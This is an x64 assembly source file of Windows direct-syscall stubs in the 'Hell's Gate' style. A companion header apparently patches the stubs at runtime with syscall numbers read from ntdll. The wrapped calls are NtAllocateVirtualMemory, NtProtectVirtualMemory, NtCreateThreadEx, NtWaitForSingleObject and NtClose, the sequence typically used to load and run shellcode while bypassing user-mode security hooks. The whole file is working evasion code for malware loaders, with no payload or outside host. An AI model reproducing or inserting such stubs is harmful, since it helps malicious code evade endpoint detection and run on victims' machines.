# ============================================================================
# syscalls.asm - x64 direct-syscall stubs (GAS / mingw-w64, AT&T syntax)
# ----------------------------------------------------------------------------
# Each stub is a naked marker function. hellsgate.h reads the 4C 8B D1 B8
# prologue, pulls the SSN out of ntdll, and writes it at offset +5 (the imm32
# of `mov eax, imm32`). Only the number is borrowed from ntdll, never the code.
#
# marker layout:  4C 8B D1          mov r10, rcx
#                 B8 xx xx xx xx    mov eax, <SSN>     <- patched at runtime
#                 0F 05             syscall
#                 C3                ret
#
# Symbols are emitted with their bare C names - MinGW/COFF on x86_64 applies no
# leading underscore, so `SysNtClose` in C resolves to `SysNtClose` here.
# ============================================================================

    .text

.macro SYSCALL_STUB name
    .global \name
\name:
    .byte   0x4c, 0x8b, 0xd1        # mov r10, rcx (canonical encoding)
    mov     $0x00000000, %eax       # SSN placeholder - patched at runtime
    syscall
    ret
.endm

    SYSCALL_STUB SysNtAllocateVirtualMemory
    SYSCALL_STUB SysNtProtectVirtualMemory
    SYSCALL_STUB SysNtCreateThreadEx
    SYSCALL_STUB SysNtWaitForSingleObject
    SYSCALL_STUB SysNtClose
